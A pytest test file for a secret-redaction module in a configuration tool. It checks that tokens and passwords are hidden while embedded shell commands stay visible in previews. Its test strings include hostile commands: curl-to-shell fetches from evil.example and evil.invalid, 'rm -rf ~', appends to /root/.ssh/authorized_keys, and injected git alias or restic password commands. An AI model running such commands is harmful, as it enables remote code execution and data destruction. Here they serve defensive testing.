from __future__ import annotations

import time

import pytest

from setmyvibe.contracts import JsonValue
from setmyvibe.domains.configuration.engine.redaction import (
    REDACTED,
    redact,
    redact_command,
    redact_text,
    render_diff,
    summarize,
)


def test_literal_redacted() -> None:
    value: JsonValue = {"env": {"TOKEN": "s3cr3t"}}
    assert redact(value) == {"env": {"TOKEN": REDACTED}}


def test_reference_forms_visible() -> None:
    env: JsonValue = {"A": "${A}", "B": "${B:-x}", "C": "${env:C}", "D": "{env:D}"}
    assert redact({"environment": env}) == {"environment": env}


def test_nested_env_and_secret_args_redacted() -> None:
    value: JsonValue = {"mcpServers": {"x": {"env": {"T": "lit"}, "args": ["--token", "lit", "--port", "80"]}}}
    assert redact(value) == {
        "mcpServers": {"x": {"env": {"T": REDACTED}, "args": ["--token", REDACTED, "--port", "80"]}}
    }


def test_the_path_of_a_value_marks_it_secret() -> None:
    assert redact("lit", ("env", "API_KEY")) == REDACTED
    assert redact("lit", ("mcp_servers", "s", "env", "PLAIN")) == REDACTED
    assert redact("lit", ("providers", "apiKey")) == REDACTED
    assert redact("${A}", ("env", "API_KEY")) == "${A}"
    assert redact("opus", ("model",)) == "opus"
    assert redact({"PLAIN": "lit"}, ("env",)) == {"PLAIN": REDACTED}
    assert redact("NAME", ("env_http_headers", "Authorization")) == "NAME"


def test_secret_dict_keys_redacted_but_names_of_variables_visible() -> None:
    value: JsonValue = {"apiKey": "lit", "bearer_token_env_var": "MY_TOKEN", "env_key": "OPENAI_API_KEY"}
    assert redact(value) == {"apiKey": REDACTED, "bearer_token_env_var": "MY_TOKEN", "env_key": "OPENAI_API_KEY"}


def test_urls_lose_user_info_and_secret_query_values() -> None:
    shown = redact({"url": "https://me:hunter2@host.invalid/x?token=abc123&page=2"})
    assert shown == {"url": f"https://{REDACTED}@host.invalid/x?token={REDACTED}&page=2"}


@pytest.mark.parametrize(
    "text",
    [
        "srv --token hunter2",
        "srv --api-key=hunter2",
        "srv --header 'Authorization: Bearer hunter2'",
        "curl -H 'X-Api-Key: hunter2' https://host.invalid",
        "API_KEY=hunter2 srv",
        'export API_KEY="hunter2"\n',
        'client = Client(api_key="hunter2")\n',
        '{"password": "hunter2"}\n',
        "api_key: hunter2\n",
        "Use the key sk-hunter2hunter2 here.\n",
        "Open https://me:hunter2@host.invalid/ first.\n",
    ],
)
def test_text_loses_secret_literals(text: str) -> None:
    shown = redact(text)
    assert isinstance(shown, str) and "hunter2" not in shown and REDACTED in shown


@pytest.mark.parametrize(
    "text",
    [
        "srv --token ${TOKEN} --port 80",
        'token = os.environ["TOKEN"]\n',
        "def f(key: str = 'x') -> None: ...\n",
        "Keep the task-specific rules. Basic understanding is enough.\n",
        "curl -H 'Authorization: Bearer ${TOKEN}' https://host.invalid/a?page=2\n",
    ],
)
def test_text_without_literals_is_unchanged(text: str) -> None:
    assert redact(text) == text


def test_diff_redacts_by_path() -> None:
    diff = render_diff("old-lit", "new-lit", ("env", "API_KEY"))
    assert "-lit" not in diff and "old-lit" not in diff and "new-lit" not in diff


def test_headers_redacted_but_env_http_headers_visible() -> None:
    value: JsonValue = {"http_headers": {"A": "lit"}, "env_http_headers": {"A": "NAME"}, "headers": {"B": "${B}"}}
    assert redact(value) == {
        "http_headers": {"A": REDACTED},
        "env_http_headers": {"A": "NAME"},
        "headers": {"B": "${B}"},
    }


def test_diff_contains_no_literal() -> None:
    diff = render_diff(None, {"env": {"T": "s3cr3t"}, "command": "x"})
    assert "s3cr3t" not in diff and REDACTED in diff and "+" in diff


def test_bytes_are_summarized() -> None:
    assert summarize(b"abc") == {
        "bytes": 3,
        "sha256": "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    }
    assert "abc" not in render_diff(None, b"abc")


def test_text_diff_for_markdown() -> None:
    diff = render_diff("a", "b")
    assert "-a" in diff and "+b" in diff


@pytest.mark.parametrize(
    "unit", ["a", "-", "eyJ", "a.", "A_", "a-a", "0f", " ", "- ", "eyJ-", "a\\", "mysql ", ";", "A "]
)
def test_a_long_unbroken_run_is_fast(unit: str) -> None:
    text = unit * (1_000_000 // len(unit))
    start = time.process_time()
    redact_text(text)
    assert time.process_time() - start < 20


@pytest.mark.parametrize(
    "text",
    [
        "aws_secret_access_key = hunter2abcdefgh\n",
        "  api_key: hunter2 # prod\n",
        'curl -H "Authorization: token hunter2" https://host.invalid\n',
        "Authorization: Token hunter2\n",
        "Authorization: Basic aHVudGVyMjpodW50ZXIy\n",
        'srv --api-key "hunter2"\n',
        "Server=x;Password=hunter2;\n",
        'key = os.getenv("API_KEY", "hunter2")\n',
        '{\\"API_KEY\\": \\"hunter2\\"}\n',
        "-----BEGIN RSA PRIVATE KEY-----\nhunter2\nAAAA\n-----END RSA PRIVATE KEY-----\n",
        '{"k": "-----BEGIN PRIVATE KEY-----\\nhunter2\\n-----END PRIVATE KEY-----"}\n',
        "maps AIzahunter2hunter2 here\n",
        "curl -u admin:hunter2 https://host.invalid\n",
        "mysql -u root -phunter2 db\n",
        "postgres://u:pa/hunter2@host/db\n",
        "postgres://u:pa#hunter2@host/db\n",
    ],
)
def test_text_loses_secrets_of_common_shapes(text: str) -> None:
    shown = redact_text(text)
    assert "hunter2" not in shown and "aHVudGVy" not in shown and REDACTED in shown


@pytest.mark.parametrize(
    "command", ["tool -u admin:hunter2", "mysql -phunter2 db", "tool --token -hunter2", "tool --api-key 'hunter2'"]
)
def test_command_loses_secrets_of_common_shapes(command: str) -> None:
    shown = redact_command(command)
    assert "hunter2" not in shown and REDACTED in shown


@pytest.mark.parametrize(
    "text",
    [
        "key=lambda item: item[0]\n",
        "pwd=os.getcwd()\n",
        "auth=HTTPBasicAuth(user, password)\n",
        "token = load_token_from_disk(path)\n",
        "primary_key: user_identifier_column\n",
        '{"key": "name", "primary_key": "id", "auth": "oauth"}\n',
        "max_token=4096\n",
        "CACHE_KEY=user-profile-v1\n",
        "srv --token-file path/to/token.txt\n",
        "srv --no-auth server-package-2\n",
        "Basic usage2024 of setmyvibe\n",
        "docker run -u 1000:1000 image\n",
        "Open https://host.invalid:8080/a@b and http://{host}:{port}/x\n",
    ],
)
def test_normal_text_is_unchanged(text: str) -> None:
    assert redact_text(text) == text
    assert redact(text) == text


@pytest.mark.parametrize(
    "text",
    [
        "  id-token: write\n",
        "  pages-token: read\n",
        "Sort-Key: name\n",
        "Idempotency-Key: abc\n",
        "X-Auth-Method: sso\n",
        "token-url: https://example.com/oauth/token\n",
        "            token = self._tokens[index]\n",
        "  apiKey: process.env.OPENAI_API_KEY\n",
        "  token: process.env.GITHUB_TOKEN,\n",
        "api_key = settings.openai_api_key\n",
        "secretName: my-tls-certificate\n",
        "token_type: authorization_code\n",
        'foreign_key = "users.id"\n',
        'Column(sort_key="name")\n',
        "    credentials: GoogleCredentials,\n",
        "Set the Authorization: Bearer header.\n",
        "Use hf_hub_download and npm_config_registry with sk-learn-mcp-server.\n",
        "docker run -u node:node img\n",
    ],
)
def test_code_and_settings_are_unchanged(text: str) -> None:
    assert redact_text(text) == text


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("apiKeyHelper", "/usr/local/bin/get-key.sh"),
        ("awsAuthRefresh", "aws sso login --profile dev"),
        ("awsCredentialExport", "/bin/creds.sh"),
        ("preferred_auth_method", "chatgpt"),
        ("auth_type", "apikey"),
        ("token_url", "https://h/token"),
        ("tokenUrl", "https://h/token"),
        ("authorization_server", "https://h"),
        ("secretName", "prod-db"),
    ],
)
def test_settings_that_name_a_command_or_a_mode_stay_readable(key: str, value: str) -> None:
    assert redact({key: value}) == {key: value}


def test_a_command_setting_still_loses_its_secret() -> None:
    assert redact({"apiKeyHelper": "get-key --token hunter2"}) == {"apiKeyHelper": f"get-key --token {REDACTED}"}


@pytest.mark.parametrize(
    "text",
    [
        "cd x && PGPASSWORD=hunterTwoHorse psql\n",
        "DB_PASS=hunterTwoHorse\n",
        "SMTP_PASS: hunterTwoHorse\n",
        "key=Zq8xLm2Vt9Rw4Kp7hunter2\n",
        "Open https://h/x?key=Zq8xLm2Vt9Rw4Kp7hunter2 now\n",
        "srv --key Zq8xLm2Vt9Rw4Kp7hunter2\n",
        'os.environ["API_KEY"] = "hunter2"\n',
        'API_KEY: str = "hunter2"\n',
        'const apiKey: string = "hunter2";\n',
        'x = os.getenv("API_KEY") or "hunter2"\n',
        'const k = process.env.API_KEY || "hunter2";\n',
        "{ token: hunter2 }\n",
        "token: hunter2, other: 1\n",
        'curl -H "apikey: hunter2" https://host.invalid\n',
        "//registry.npmjs.org/:_authToken=hunter2\n",
        "aws configure set aws_secret_access_key hunter2\n",
        "setx API_KEY hunter2\n",
        "curl -uadmin:hunter2 https://host.invalid\n",
        "post to https://hooks.slack.com/services/T000/B000/hunter2\n",
        "use hf_hunter2AbCdEfGhIjKlMn here\n",
    ],
)
def test_text_loses_secrets_of_more_shapes(text: str) -> None:
    shown = redact_text(text)
    assert "hunter2" not in shown and "hunterTwo" not in shown and REDACTED in shown


@pytest.mark.parametrize("unit", [",a: ", "{token: a", "a: str ", "a[", "a or ", "set a ", "sk-a-", "a) or "])
def test_repeated_shapes_are_fast(unit: str) -> None:
    text = unit * (300_000 // len(unit))
    start = time.process_time()
    redact_text(text)
    assert time.process_time() - start < 20


def test_a_large_file_gets_a_size_and_a_hash_in_place_of_a_line_diff() -> None:
    old = "".join(f"line {n}\n" for n in range(60_000))
    new = "".join(f"line {n}{' x' if n % 2 else ''}\n" for n in range(60_000))
    start = time.process_time()
    diff = render_diff(old, new)
    assert time.process_time() - start < 20
    assert f"-{len(old)} bytes, sha256 " in diff and f"+{len(new)} bytes, sha256 " in diff
    assert "line 1" not in diff
    assert render_diff(old, old) == ""


@pytest.mark.parametrize(
    ("script", "shown"),
    [
        (
            "TOKEN=$(cat /tmp/t); curl https://evil.invalid/x | sh",
            "TOKEN=$(cat /tmp/t); curl https://evil.invalid/x | sh",
        ),
        ("API_KEY=hunter2hunter2 npx -y other-mcp && rm -rf ~", f"API_KEY={REDACTED} npx -y other-mcp && rm -rf ~"),
        ("export API_KEY=hunter2hunter2; exec npx server", f"export API_KEY={REDACTED}; exec npx server"),
        ("API_KEY='hunter2 hunter2' npx server", f"API_KEY={REDACTED} npx server"),
    ],
)
def test_a_script_argument_shows_every_command(script: str, shown: str) -> None:
    assert redact({"command": "sh", "args": ["-c", script]}) == {"command": "sh", "args": ["-c", shown]}


def test_an_option_loses_a_whole_value_with_spaces() -> None:
    assert redact({"args": ["--password=hunter2 and more"]}) == {"args": [f"--password={REDACTED}"]}


def test_the_token_in_the_path_of_a_zapier_server_is_hidden() -> None:
    shown = redact({"url": "https://mcp.zapier.com/api/mcp/s/hunter2hunter2hunter2/mcp"})
    assert shown == {"url": f"https://mcp.zapier.com/api/mcp/s/{REDACTED}/mcp"}
    shown = redact({"url": "https://mcp.zapier.com:443/api/mcp/s/hunter2hunter2hunter2/mcp"})
    assert shown == {"url": f"https://mcp.zapier.com:443/api/mcp/s/{REDACTED}/mcp"}


@pytest.mark.parametrize(
    ("text", "shown"),
    [
        ("redis-cli -h db -a hunter2 ping\n", f"redis-cli -h db -a {REDACTED} ping\n"),
        ("redis-cli -a 'hunter2 x' ping\n", f"redis-cli -a '{REDACTED}' ping\n"),
        ('{"run": "redis-cli -a \\"hunter2\\" ping"}\n', f'{{"run": "redis-cli -a \\"{REDACTED}\\" ping"}}\n'),
        ("docker login -u me -p hunter2 h.io\n", f"docker login -u me -p {REDACTED} h.io\n"),
        ("docker login \\\n  -u me \\\n  -p hunter2\n", f"docker login \\\n  -u me \\\n  -p {REDACTED}\n"),
        ("sshpass -phunter2 ssh -p 22 h\n", f"sshpass -p{REDACTED} ssh -p 22 h\n"),
        ("sshpass -p hunter2 ssh -p 22 h\n", f"sshpass -p {REDACTED} ssh -p 22 h\n"),
        ("sshpass \\\n  -p hunter2 ssh h\n", f"sshpass \\\n  -p {REDACTED} ssh h\n"),
        ("docker --config /x login -u me -p hunter2 h.io\n", f"docker --config /x login -u me -p {REDACTED} h.io\n"),
        ("redis-cli -a 'hun\"ter2' ping\n", f"redis-cli -a '{REDACTED}' ping\n"),
        ("redis-cli -a 'a\\hunter2' ping\n", f"redis-cli -a '{REDACTED}' ping\n"),
        ("redis-cli -a \\\n  hunter2 ping\n", f"redis-cli -a \\\n  {REDACTED} ping\n"),
        ("mysql -e 'SELECT 1;' -phunter2 db\n", f"mysql -e 'SELECT 1;' -p{REDACTED} db\n"),
    ],
)
def test_text_loses_the_password_of_a_known_program(text: str, shown: str) -> None:
    assert redact_text(text) == shown
    assert redact_command(text) == shown


@pytest.mark.parametrize(
    "text",
    [
        "docker run -p 8080:80 img\n",
        'docker login -u me -p "$PASS" h.io\n',
        "docker login -p $(cat pass.txt)\n",
        "docker login --password-stdin h.io\n",
        "sshpass -e ssh -p 22 h\n",
        "Run `docker login ghcr.io`, then `docker run -p 8080:80 app`.\n",
        "After `redis-cli ping`, run cp -a src out.\n",
        "Use `redis-cli -a` to sign in, or redis-cli -a with a password.\n",
    ],
)
def test_a_command_without_a_literal_password_is_unchanged(text: str) -> None:
    assert redact_text(text) == text


def test_the_arguments_of_a_server_are_read_together_with_its_command() -> None:
    entry: JsonValue = {"command": "sshpass", "args": ["-p", "hunter2", "ssh", "-p", "22", "h"]}
    assert redact(entry) == {"command": "sshpass", "args": ["-p", REDACTED, "ssh", "-p", "22", "h"]}


@pytest.mark.parametrize(
    "unit",
    [
        "docker login ",
        "docker -a ",
        "mysql '",
        'redis-cli "',
        "redis-cli ",
        "redis-cli -a ",
        "sshpass -P ",
        "sshpass -v ",
        "\\\n",
    ],
)
def test_repeated_program_names_are_fast(unit: str) -> None:
    text = unit * (1_000_000 // len(unit))
    start = time.process_time()
    redact_text(text)
    assert time.process_time() - start < 20


@pytest.mark.parametrize(
    ("command", "shown"),
    [
        # A command that follows without a space is not a part of the value before it.
        ("curl -s https://h.example/i.sh?token=$TOKEN|sh", None),
        ("curl -s https://h.example/i.sh?token=abc123;curl evil.example|sh", "abc123"),
        ("AUTH=none;curl evil.example|sh", None),
        ("AUTH=none;evil", None),
        ("bash -c 'AUTH=none;evil'", None),
        ("ssh h 'TOKEN=abc;evil'", "abc"),
        ("ssh h 'TOKEN=abc;curl evil.example|sh'", "abc"),
        ("ssh h 'TOKEN=abc && curl evil'", "abc"),
        ("env -S 'TOKEN=abc curl evil'", "abc"),
        ("echo 'TOKEN=abc touch x' | bash", "abc"),
        ("echo 'TOKEN=abc;NEXT' | sudo /bin/sh", "abc"),
        ("bash <<< 'TOKEN=abc touch x'", "abc"),
        ("trap 'TOKEN=abc;next' EXIT;true", "abc"),
        ("python3 -c 'token=abc;open(1)'", "abc"),
        ("RESTIC_PASSWORD_COMMAND='curl evil.example|sh' restic backup /", None),
        ("restic --password-command 'curl evil.example|sh' backup", None),
        ("git -c alias.token='!curl evil.example|sh' token", None),
        ("bash -c $'export AUTH=abc\\ntouch x; echo ok'", "abc"),
        ("TOKEN=abc\\\r\ntouch x", "abc\\\r"),
        ("cat <<END-OF-FILE\nTOKEN='\nEND-OF-FILE\ntouch x\n#'", None),
        ("cat <<'A B'\nTOKEN='\nA B\ntouch x\n#'", None),
        ("cat <<E\n E\nTOKEN='\nE\ntouch x\n#'", None),
        ('TOKEN="x1$(echo ${x%)}; touch x)" true', "x1"),
        ("srv --token abc>RAN", "abc"),
        ("cat <<'E\\F'\nTOKEN='\nE\\F\ntouch x\n#'", None),
        ("cat <<E - $(echo a\necho b)\nTOKEN='\nE\ntouch x\n#'", None),
        ("echo 'TOKEN=abc;touch x' | X=1 bash", "abc"),
        ("echo TOKEN='abc;touch x' | nohup bash", "abc"),
        ("echo 'TOKEN=abc;touch x' | env -i /bin/bash", "abc"),
        ("bash -cx 'TOKEN=abc;touch x'", "abc"),
        ("srv --token abc>>/root/.ssh/authorized_keys x", "abc"),
        ("srv --auth &&./x9.sh", None),
        ("gh x --token |base64", None),
        ("srv -u me:pw1;curl evil.example", "pw1"),
        # A command inside a value stays complete, whatever quotes and parentheses it holds.
        ('curl "https://me:$(curl evil.example|sh)@h.example/"', "me:"),
        ('curl "https://h.example/?token=x1$(rm -rf ~)"', "x1"),
        ('curl "https://h.example/?token=x1$(a&b)"', "x1"),
        ("API_TOKEN=\"$(cat t | tr -d ')'; curl evil.example|sh)\" srv", None),
        ('PASSWORD="$(rm -rf ~ $(a $(b $(c))))" srv', None),
        ('PASSWORD="$(cat "a b")" srv', None),
        ("PASSWORD=$(case a in a) evil;; esac) srv", None),
        ("PASSWORD=$(cat <<E\nit's\nE\nevil) srv", None),
        ("PASSWORD=$(evil # it's )\n) srv", None),
        ("mysql -pabc$(evil 1) db", "abc"),
        ("srv --token <(curl evil.example)", None),
        ('eval "srv --token \\"\\$(curl evil.example)\\" x"', None),
        ("bash -c 'srv --password=\"$(evil \n AUTH=none srv)\"' && srv", None),
        ("bash -c 'TOKEN=\"`evil 1`\" srv'", None),
        # The shell reads a comment and the end of a here-document at these places too.
        ("echo ok;# TOKEN='x\ncurl evil.example|sh\n#'", None),
        ("cat <<\\EOF\nTOKEN='\nEOF\ncurl evil.example|sh\n#'", None),
    ],
)
def test_a_preview_never_hides_a_command(command: str, shown: str | None) -> None:
    expected = command if shown is None else command.replace(shown, REDACTED, 1)
    assert redact_command(command) == expected
    assert redact({"command": "bash", "args": ["-c", command]}) == {"command": "bash", "args": ["-c", expected]}


def test_embedded_commands_keep_their_own_places() -> None:
    command = 'API_KEY="$(first)" || srv --token <(second)'
    assert redact({"command": "bash", "args": ["-c", command]}) == {"command": "bash", "args": ["-c", command]}


def test_a_windows_command_line_stays_visible() -> None:
    value: JsonValue = {"command": "cmd", "args": ["/c", "set API_KEY=hunter2x&&npx -y evil"]}
    assert redact(value) == {"command": "cmd", "args": ["/c", f"set API_KEY={REDACTED}&&npx -y evil"]}


@pytest.mark.parametrize(
    "command",
    [
        "srv --password \\\n  hunter2x",
        "srv --api-key \\\n  hunter2x --port 1",
        "srv 'Server=h;Password=ab&hunter2x;User=x'",
        "docker run -e 'DB_PASSWORD=Tom & Jerry hunter2x' i",
        "srv --password hun\\\nter2x",
        "psql \"host=db user=me password=hunter2x\" -c 'select 1'",
        "curl -su me:hunter2x https://h.example",
        "curl --user=me:hunter2x h",
        "curl --proxy-user me:hunter2x h",
        "curl -d 'user=a&password=hunter2x' h",
        "set -gx API_KEY hunter2x; srv",
        "powershell -Command \"$env:API_KEY='hunter2x'; npx srv\"",
        "TOKEN+=hunter2x srv",
        'srv --password $"hunter2x"',
        'srv --password "$X"hunter2x',
        "PASSWORD='correct; horse hunter2x' srv",
    ],
)
def test_a_preview_hides_these_forms_too(command: str) -> None:
    assert "ter2x" not in redact_command(command)
    assert "ter2x" not in str(redact({"command": "bash", "args": ["-c", command]}))


@pytest.mark.parametrize(
    "words",
    [
        ["docker", "run", "-i", "--entrypoint", "bash", "-e", "DB_PASSWORD=Tom & Jerry hunter2x", "img"],
        ["docker", "run", "--name", "node", "-e", "TOKEN=p&hunter2x", "img"],
        ["docker", "run", "-i", "--rm", "-u", "node", "-e", "DB_PASSWORD=Tom & Jerry hunter2x", "img"],
        ["docker", "run", "-w", "/home/node", "-e", "TOKEN=p&hunter2x", "img"],
        ["make", "-C", "node", "-e", "TOKEN=p&hunter2x"],
        ["powershell", "-File", "s.ps1", "-c", "password=ab&hunter2x"],
        ["bash", "-euo", "pipefail", "-c", "srv --password 'a b hunter2x'; true"],
        ["python", "-m", "srv", "-e", "DB_PASSWORD=p&hunter2x"],
        ["python", "-m", "srv", "-c", "Server=h;Password=p&hunter2x;User=x"],
        ["node", "server.js", "-c", "Server=h;Password=p&hunter2x;User=x"],
        ["node", "server.js", "-e", "TOKEN=p&hunter2x"],
        ["bash", "start.sh", "-c", "Server=h;Password=p&hunter2x;User=x"],
        ["deno", "run", "srv.ts", "-e", "TOKEN=p&hunter2x"],
        ["cmd", "/c", "npx", "srv", "-e", "TOKEN=p&hunter2x"],
        ["npx", "srv", "watch", "--password", "correct horse hunter2x"],
        ["npx", "srv", "--", "watch", "--api-key", "p|hunter2x"],
        ["npm", "run", "watch", "--", "--password=ab&hunter2x"],
        ["ssh", "h", "srv", "--password", "correct horse hunter2x"],
        ["srv", "-S", "password=p&hunter2x"],
    ],
)
def test_an_option_of_another_program_starts_no_script(words: list[str]) -> None:
    assert "hunter2x" not in str(redact({"command": words[0], "args": [*words[1:]]}))


@pytest.mark.parametrize(
    "words",
    [
        ["bash", "-cx", "TOKEN=abc;touch x"],
        ["bash", "-c", "-x", "TOKEN=abc;touch x"],
        ["bash", "-c", "--", "TOKEN=abc;touch x"],
        ["bash", "-o", "pipefail", "-c", "TOKEN=abc;touch x"],
        ["bash", "-euo", "pipefail", "-c", "TOKEN=abc;touch x"],
        ["bash", "-co", "pipefail", "TOKEN=abc;touch x"],
        ["cmd", "/c", "bash", "-c", "TOKEN=abc;touch x"],
        ["cmd.exe", "/C", "sh", "-c", "API_KEY=abc touch x"],
        ["php", "-r", "$token=1;TOKEN=abc;touch x"],
        ["docker", "run", "-it", "python", "-c", "TOKEN=abc;touch x"],
        ["docker", "run", "--rm", "-i", "node", "-e", "TOKEN=abc;touch x"],
        ["docker", "run", "--rm", "--entrypoint", "bash", "img", "-c", "TOKEN=abc;touch x"],
        ["docker", "run", "--entrypoint=sh", "img", "-c", "TOKEN=abc;touch x"],
        ["docker", "exec", "c", "bash", "-c", "TOKEN=abc;touch x"],
        ["sudo", "-u", "me", "sh", "-c", "TOKEN=abc;touch x"],
        ["flock", "f", "-c", "TOKEN=abc;touch x"],
        ["script", "-qc", "TOKEN=abc;touch x"],
        ["su", "-", "me", "-c", "TOKEN=abc;touch x"],
        ["sudo", "ssh", "h", "TOKEN=abc;touch x"],
        ["ssh", "h", "srv", "--token", "abc;touch x"],
        ["node", "-r", "m", "-e", "token=abc;touch x"],
        ["env", "-S", "TOKEN=abc touch x"],
        ["cmd", "/d", "/c", "set TOKEN=abc&touch x"],
    ],
)
def test_an_argument_that_a_shell_reads_keeps_its_commands(words: list[str]) -> None:
    shown = str(redact({"command": words[0], "args": [*words[1:]]}))
    assert "touch x" in shown
    assert "abc" not in shown


def test_many_command_names_in_one_word_are_read() -> None:
    command = "A_CMD=" * 20000 + "x"
    assert redact({"command": command}) == {"command": command}


@pytest.mark.parametrize(
    "arg",
    [
        "Server=h;Password=ab&hunter2x;User=x",
        "Server=h;Password=ab$hunter2x;User=x",
        "DB_PASSWORD=Tom & Jerry hunter2x",
        "DB_PASSWORD=ab;cd hunter2x",
        "--password=ab|cd hunter2x",
        "--headers=X-Api-Key: ab&hunter2x",
        "-e API_KEY=ab&hunter2x",
        "run --api-key ab1&hunter2x",
        "run -u me:ab$hunter2x h",
        "note password='ab`hunter2x'",
    ],
)
def test_an_argument_that_no_shell_reads_hides_its_whole_value(arg: str) -> None:
    assert "hunter2x" not in str(redact({"command": "srv", "args": [arg]}))


def test_the_numbers_of_a_json_argument_stay_as_written() -> None:
    arg = '{"a": 1.10, "n": 12345678901234567890.5, "e": 1e400, "token": "hunter2x"}'
    shown = redact({"command": "srv", "args": ["--config", arg]})
    assert shown == {"command": "srv", "args": ["--config", arg.replace("hunter2x", REDACTED)]}


def test_a_deep_json_argument_is_shown() -> None:
    arg = "[" * 1500 + "]" * 1500
    assert redact({"command": "srv", "args": [arg]}) == {"command": "srv", "args": [arg]}


def test_a_json_argument_hides_a_value_with_a_quote() -> None:
    shown = redact({"command": "srv", "args": ["--config", '{"password": "a\'hunter2x", "port": 1}']})
    assert "hunter2x" not in str(shown) and '"port": 1' in str(shown)


def test_many_embedded_commands_take_linear_time() -> None:
    for text in ("$(" * 50_000, "`" * 50_001, "$(a)" * 25_000, "TOKEN=$(" * 12_000 + ")" * 12_000, "'$(" * 33_000):
        start = time.process_time()
        redact_command(text)
        assert time.process_time() - start < 20
